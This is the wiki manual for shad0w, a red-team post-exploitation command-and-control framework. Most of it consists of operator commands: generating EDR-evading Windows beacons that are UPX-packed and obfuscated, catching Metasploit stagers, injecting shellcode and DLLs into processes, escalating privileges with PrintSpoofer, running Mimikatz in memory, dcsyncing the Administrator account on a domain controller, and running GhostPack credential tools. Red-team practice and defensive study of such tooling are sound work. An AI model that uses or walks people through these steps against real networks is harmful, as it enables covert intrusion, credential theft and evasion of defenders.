# Table of Contents

[Introduction](https://github.com/bats3c/shad0w/wiki#introduction)  
* [Requirements](https://github.com/bats3c/shad0w/wiki#requirements)  
* [Installation](https://github.com/bats3c/shad0w/wiki#installation)  
* [Starting shad0w](https://github.com/bats3c/shad0w/wiki#starting-shad0w)

[Beacons](https://github.com/bats3c/shad0w/wiki#beacons)  
* [Payload](https://github.com/bats3c/shad0w/wiki#payload)  
* [Address](https://github.com/bats3c/shad0w/wiki#address)  
* [Port](https://github.com/bats3c/shad0w/wiki#port)  
* [Jitter](https://github.com/bats3c/shad0w/wiki#jitter)  
* [Format](https://github.com/bats3c/shad0w/wiki#format)  
* [Output](https://github.com/bats3c/shad0w/wiki#output)  
* [No Shrink](https://github.com/bats3c/shad0w/wiki#no-shrink)  
* [Debug Mode](https://github.com/bats3c/shad0w/wiki#debug-mode)  
* [Example](https://github.com/bats3c/shad0w/wiki#example)

[Setting Up the C2](https://github.com/bats3c/shad0w/wiki#setting-up-the-c2)  
* [Address](https://github.com/bats3c/shad0w/wiki#address-1)  
* [Port](https://github.com/bats3c/shad0w/wiki#port-1)  
* [Key](https://github.com/bats3c/shad0w/wiki#key)  
* [Certificate](https://github.com/bats3c/shad0w/wiki#certificate)  
* [Mirror](https://github.com/bats3c/shad0w/wiki#mirror)  
* [Debug Mode](https://github.com/bats3c/shad0w/wiki#debug-mode-1)  
* [Endpoint](https://github.com/bats3c/shad0w/wiki#endpoint)  
* [Example](https://github.com/bats3c/shad0w/wiki#example-1)  

[Catching Meterpreter Callbacks](https://github.com/bats3c/shad0w/wiki#catching-meterpreter-callbacks)

[Interacting with Beacons](https://github.com/bats3c/shad0w/wiki#interacting-with-beacons)  
* [File System](https://github.com/bats3c/shad0w/wiki#file-system)  
* [Process Management](https://github.com/bats3c/shad0w/wiki#process-management)  
* [Privilege Escalation](https://github.com/bats3c/shad0w/wiki#privilege-escalation)  
* [In Memory Code Execution](https://github.com/bats3c/shad0w/wiki#in-memory-code-execution)  
* [SOCKS Proxy](https://github.com/bats3c/shad0w/wiki#socks-proxy)  
* [Unmanaged PowerShell](https://github.com/bats3c/shad0w/wiki#unmanaged-powershell)  
* [.NET Enumeration](https://github.com/bats3c/shad0w/wiki#net-enumeration)  
* [GhostPack](https://github.com/bats3c/shad0w/wiki#ghostpack)  
* [BloodHound](https://github.com/bats3c/shad0w/wiki#bloodhound)  
* [Mimikatz](https://github.com/bats3c/shad0w/wiki#mimikatz)  
* [Killing a Beacon](https://github.com/bats3c/shad0w/wiki#killing-a-beacon)

[The Future](https://github.com/bats3c/shad0w/wiki#the-future)  
***

# Introduction

Post exploitation is large part of a red team engagement. While many organizations begin to mature and start to deploy a wide range of sophisticated Endpoint Detection & Response (EDR) solutions onto their networks, it requires us as attackers to also mature. We need to upgrade our arsenal to give us the capabilities to successfully operate on advanced networks. This is why shad0w was built.

shad0w is a post exploitation framework that is designed to operate covertly on advanced networks, providing the operator with much greater control over their engagements.

This wiki will serve as the documentation for how to use shad0w. It will be kept up to date with directions on how to use the latest features as they are released.

If you want to help with the development, feel free to make pull requests or DM me on twitter @_batsec_ or on Discord at the Porchetta Industries server on the shad0w channel.

### Requirements

shad0w is designed to be ran inside of Docker. This will make life easier for the operator as it has some very specific dependencies which are required for it to function correctly.

```
sudo apt install -y docker.io
sudo systemctl enable docker --now
docker
```

### Installation

```
git clone https://github.com/bats3c/shad0w.git  
cd shad0w  
sudo ./shad0w install
```

It takes about 10 minutes to build a Docker container called shad0w. 

### Starting shad0w

Once the build is finished, you will be able to use the shad0w command. This command should be used to launch shad0w rather than running it manually via Docker.

```
shad0w --help
usage: shad0w [-h] {listen,beacon,update} ...

positional arguments:
  {listen,beacon,update}
                        shad0w C2 functions
    listen              Tell shad0w to listen for connections
    beacon              Tell shad0w to create a beacon
    update              Update shad0w

optional arguments:
  -h, --help            show this help message and exit
```

# Beacons

shad0w implants are called beacons. There are two types of beacons:
* Secure beacons are designed to operate in environments where it is vital to remain undetected.
* Insecure beacons are for environments where security is much more relaxed.

```
shad0w beacon --help
usage: shad0w beacon [-h] -p PAYLOAD -H ADDRESS [-P PORT] [-j JITTER] -f {raw,exe,psh,dll} -o OUT [-n] [-d]

optional arguments:
  -h, --help            show this help message and exit
  -p PAYLOAD, --payload PAYLOAD
                        Beacon payload to use
  -H ADDRESS, --address ADDRESS
                        Address the beacon will connect to
  -P PORT, --port PORT  Port the beacon will connect on
  -j JITTER, --jitter JITTER
                        Jitter the beacon should use when connecting back
  -f {raw,exe,psh,dll}, --format {raw,exe,psh,dll}
                        Format to store the beacon payload as
  -o OUT, --out OUT     File to store the beacon in
  -n, --no-shrink       Leave the file at its final size, do not attempt to shrink it
  -d, --debug           Start debug mode
```

Beacons have two payload options:
* Staged payloads only contain a stub, which will download and execute the rest of the payload.
* Static payloads are self contained and store all the beacon code inside. This will cause the payload to be much larger in size.

There is also support for Metasploit reverse_https stagers, which will be covered in more detail later.

### Payload

The payload is controlled with the -p flag. The format consists of arch / os / security / static.

To generate a 64-bit secure staged Windows beacon, the payload string would be `x64/windows/secure`.  
To generate a static beacon, the payload string would be `x64/windows/secure/static`. 

Currently there is only support for 64-bit Windows. In the future, there will be a much wider range of architectures and operating systems supported.

### Address

The IP address or domain that the beacon will callback to. This can either be a redirector or the C2 depending on your tradecraft. This option is set with the -H flag.

### Port

The port that the beacon will call back on. By default, this is set to 443. This option can be changed with the -P flag.

### Jitter

The delay between callbacks that the beacon will make. By default, this is set to 1 second. This option can be changed with the -j flag.

### Format

The format of the beacon. Currently there are 4 different formats: EXE, DLL, PowerShell and ShellCode. They correspond to exe, dll, psh and raw respectively. This option is set with the -f flag.

### Output

The file used to store the generated beacon. This option is set with the -o flag.

### No Shrink

Because of the JSON library that the beacons uses, the file size can be quite big. To reduce the file size, the EXE will be compressed via [UPX](https://upx.github.io). Obfuscation methods are then leveraged to hide the fact that UPX was used. To skip this stage, use the -n flag.

### Debug Mode

To compile the beacon in debug mode, use the -d flag.

### Example

Below is an example of generating a secure staged beacon in EXE format.

```
shad0w beacon -p x64/windows/secure -H 192.168.1.5 -f exe -o beacon.exe
The secure payload makes heavy use of new Windows features and ntdll API hooking. This can
make the payload a lot more resistant to EDR products, but can also make it more unstable.                                                              
It has been tested on:                                                                                                                                  
    x64 Windows 8.1, x64 Windows 10 (Pro & Enterprise)                                                                                                  
    x64 Windows Server 2019                                                                                                                             
It may work on other systems as well.                                                                                                                   

[+] Created beacon.exe (340992 bytes)
```

# Setting Up the C2

Each user must spin up their own C2 instance. This is done by using the `listen` argument when calling shad0w.

```
shad0w listen --help
usage: shad0w listen [-h] [-a ADDRESS] [-p PORT] [-k KEY] [-c CERT] [-m MIRROR] [-d] [-e ENDPOINT]

optional arguments:
  -h, --help            show this help message and exit
  -a ADDRESS, --address ADDRESS
                        Address shad0w will listen on (default will be 0.0.0.0)
  -p PORT, --port PORT  Port the C2 will bind to (default is 443)
  -k KEY, --key KEY     Private key for the HTTPS server
  -c CERT, --cert CERT  Certificate for the HTTPS server
  -m MIRROR, --mirror MIRROR
                        Website to mirror for if a client connects to the C2 via a web browser
  -d, --debug           Start debug mode
  -e ENDPOINT, --endpoint ENDPOINT
                        The endpoint shad0w modules will callback to
```

### Address

The IP address that the C2 will listen on. This option is set with the -a flag.

### Port

The port that the C2 will listen on. This option is set with the -p flag.

### Key

By using the -k flag, you are able to tell the C2 to use different keys. You are also able generate new defaults by running `make` in the `certs` directory.

### Certificate

By using the -c flag, you are able to tell the C2 to use different certificates. You are also able generate new defaults by running `make` in the `certs` directory.

### Mirror

The C2 provides the ability to live proxy a website. If connected to by a web browser, the C2 will proxy all content to and from the website its mirroring. This option is set with the -m flag.

### Debug Mode

This option is set with the -d flag.

### Endpoint

The first place the beacon will callback to. This can either be a redirector or the C2 depending on your tradecraft. This should be the same option you set for -H when creating a beacon. This option is set with the -e flag.

### Example

It takes about 10 seconds to compile fresh payloads for use with stagers and exploits.

```
shad0w listen -e 192.168.1.5                                                                                                                  
                                                                                                    
███████╗██╗  ██╗ █████╗ ██████╗  ██████╗ ██╗    ██╗
██╔════╝██║  ██║██╔══██╗██╔══██╗██╔═████╗██║    ██║
███████╗███████║███████║██║  ██║██║██╔██║██║ █╗ ██║
╚════██║██╔══██║██╔══██║██║  ██║████╔╝██║██║███╗██║
███████║██║  ██║██║  ██║██████╔╝╚██████╔╝╚███╔███╔╝
╚══════╝╚═╝  ╚═╝╚═╝  ╚═╝╚═════╝  ╚═════╝  ╚══╝╚══╝

[i] Starting HTTPS server (0.0.0.0:443)
shad0w ≫
No Active Beacon
```

# Catching Meterpreter Callbacks

Instead of rewriting every Metasploit exploit and auxiliary module, I figured the more sane option would be to add support for Metasploit stagers. This allows you to load a shad0w beacon instead of Meterpreter. Doing this only requires a couple of extra steps.

1. Make sure the LHOST and LPORT options point to the shad0w C2.
2. Disable the default Metasploit payload handler.
3. Set the exit function to none.
4. Set the StagerURILength. This is important so that the C2 will be able to identify a Meterpreter stager callback. It can be set to any value. but you must remember it.
5. It is only possible to stage a shad0w beacon over `reverse_https` stagers. The payload will need to be set to this.

```
msf6 > set DisablePayloadHandler true
msf6 > set EXITFUNC none
msf6 > set StagerURILength 1337
msf6 > set payload windows/x64/meterpreter/reverse_https
```

6. Set the MsfUriSize variable in shad0w to the same value as StagerURILength in Metasploit.

```
shad0w ≫ set -v MsfUriSize -d 1337
```

When the Metasploit module is ran, if it executes successfully you will be receive a shad0w beacon.

![run_exploit](https://blog.dylan.codes/content/images/2020/09/shad0w_msf_intergration.png)

[screenshot]

# Interacting with Beacons

Interacting with beacons is very simple.

The `beacons` command is used to list and interact with beacons.

```
shad0w ≫ beacons
```

[screenshot]

To interact with a beacon, use the -i flag with the beacon number.

```
shad0w ≫ beacons -i 1
```

[screenshot]

When you interact with a beacon, a white bar at the bottom of the Terminal will appear holding information about the beacon.

[screenshot]

Use `help` to show the available commands.

### File System

Use familiar Linux commands to interact with a target's file system.

Use `ls` to show files in a directory.

```
shad0w(SYSTEM@DC01) ≫ ls
shad0w(SYSTEM@DC01) ≫ ls C:\Users
```

[screenshot]

Use `cd` to change the current directory.

```
shad0w(SYSTEM@DC01) ≫ cd C:\Users
```

[screenshot]

Use `pwd` to print the current working directory.
Use `rm` to delete files.

```
shad0w(SYSTEM@DC01) ≫ pwd
shad0w(SYSTEM@DC01) ≫ rm notes.txt
```

[screenshot]

Use `mkdir` to create a new directory.

```
shad0w(SYSTEM@DC01) ≫ mkdir tools
```

[screenshot]

### Process Management

It is important once you have an active beacon that you are not confined to a single process. Shad0w allows you to list, migrate and spawn new beacons and processes.

Use `getpid` to get information about the process a beacon is running in.

```
shad0w(SYSTEM@DC01) ≫ getpid
```

[screenshot]

Use `ps` to show current processes and information about them.

```
shad0w(SYSTEM@DC01) ≫ ps
```

[screenshot]

Use `migrate` to move the current beacon into a new process.

```
shad0w(SYSTEM@DC01) ≫ migrate -p 4404
```

[screenshot]

Use `binject` to inject a new copy of the current beacon into another process.

```
shad0w(SYSTEM@DC01) ≫ binject -p 4404
```

[screenshot]

Use `shinject` and `dllinject` to inject both raw shellcode and DLLs into a process.

```
shad0w(SYSTEM@DC01) ≫ shinject -p 8725 -f shellcode.bin
shad0w(SYSTEM@DC01) ≫ dllinject -p 4267 -f yourfile.dll
```

### Privilege Escalation

Use `elevate` for privilege escalation.  
   -l     Show exploits  
   -c     Check exploit  
   -u     Use exploit

```
shad0w(LOCAL SERVICE@DC01) ≫ elevate -l
shad0w(LOCAL SERVICE@DC01) ≫ elevate -c system_printspoofer
shad0w(LOCAL SERVICE@DC01) ≫ elevate -u system_printspoofer
```

[screenshot]

### In Memory Code Execution

Use `execute` to execute .NET assemblies, DLLs, EXEs, JS, VBS or XSL files in memory.  
The file must be passed with the -f flag and any arguments with the -p flag.

```
shad0w(SYSTEM@DC01) ≫ execute -f bin/mimikatz.x64.exe
shad0w(SYSTEM@DC01) ≫ execute -f bin/mimikatz.x64.exe -p coffee
```

[screenshot]

### SOCKS Proxy

A slightly custom version of [SharpSocks](https://github.com/nettitude/SharpSocks) is currently used for SOCKS proxying. The easiest way to setup a SOCKS connection is by using the -q flag. This will open a quick connection.

```
shad0w(SYSTEM@DC01) ≫ sharpsocks -q
```

[screenshot]

Using the `server` and `listen` arguments, it is possible to create much more complex SOCKS connection.

### Unmanaged PowerShell

Use `psh` for unmanaged PowerShell execution. This option is very flexible and allows you to perform a wide range of actions.

Use the -c flag to execute a single PowerShell query.

```
shad0w(SYSTEM@DC01) ≫ psh -c Write-Output $PSversionTable
```

[screenshot]

Use the -l flag to list the currently available modules. Modules can be added by placing them in the scripts directory and rebuilding shad0w.

```
shad0w(SYSTEM@DC01) ≫ psh -l
```

[screenshot]

Use the -m flag to import modules. This will host the modules on a random path on the C2. It will then be downloaded and invoked before the command given via -c is executed.

```
shad0w(SYSTEM@DC01) ≫ psh -m GetHash -c Invoke-GetHash
shad0w(SYSTEM@DC01) ≫ psh -m GetHash,PowerUp -c Invoke-AllChecks; Invoke-GetHash
```

[screenshot]

Use the -i flag to get information about modules.

### .NET Enumeration

Use `dotnet` to list the available .NET versions.

```
shad0w(SYSTEM@DC01) ≫ dotnet
```

[screenshot]

### GhostPack

There are modules for all of the [GhostPack](https://github.com/GhostPack) binaries. This will allows you to run them from a single command, without having to execute anything.

```
shad0w(SYSTEM@DC01) ≫ seatbelt
shad0w(SYSTEM@DC01) ≫ rubeus
shad0w(SYSTEM@DC01) ≫ sharpdpapi
shad0w(SYSTEM@DC01) ≫ sharpwmi
shad0w(SYSTEM@DC01) ≫ sharpup
shad0w(SYSTEM@DC01) ≫ safetykatz
shad0w(SYSTEM@DC01) ≫ sharpdump
shad0w(SYSTEM@DC01) ≫ sharpchrome
```

[screenshot]

Using these modules, it is possible to perform a range of lateral movement techniques with ease.

### BloodHound

There is BloodHound support via the `sharphound` command. Like all modules, it supports all the command line switches of the original program.

```
shad0w(SYSTEM@DC01) ≫ sharphound
```

Once sharphound has run, use `download` to download the output.

```
shad0w(SYSTEM@DC01) ≫ download 20200920035847_BloodHound.zip
```

[screenshot]

### Mimikatz

This option extends features even further allowing you to perform actions such as dcsync and pth.

```
shad0w(SYSTEM@DC01) ≫ mimikatz -x "lsadump::dcsync /user:Administrator"
```

[screenshot]

### Killing a Beacon

Use `die` to kill a beacon. You will receive a warning. When you provide the -y command the beacon will be killed.

```
shad0w(SYSTEM@DC01) ≫ die
shad0w(SYSTEM@DC01) ≫ die -y
```

[screenshot]

# The Future

I am working on implementing a team server and GUI clients along with some cool new features.
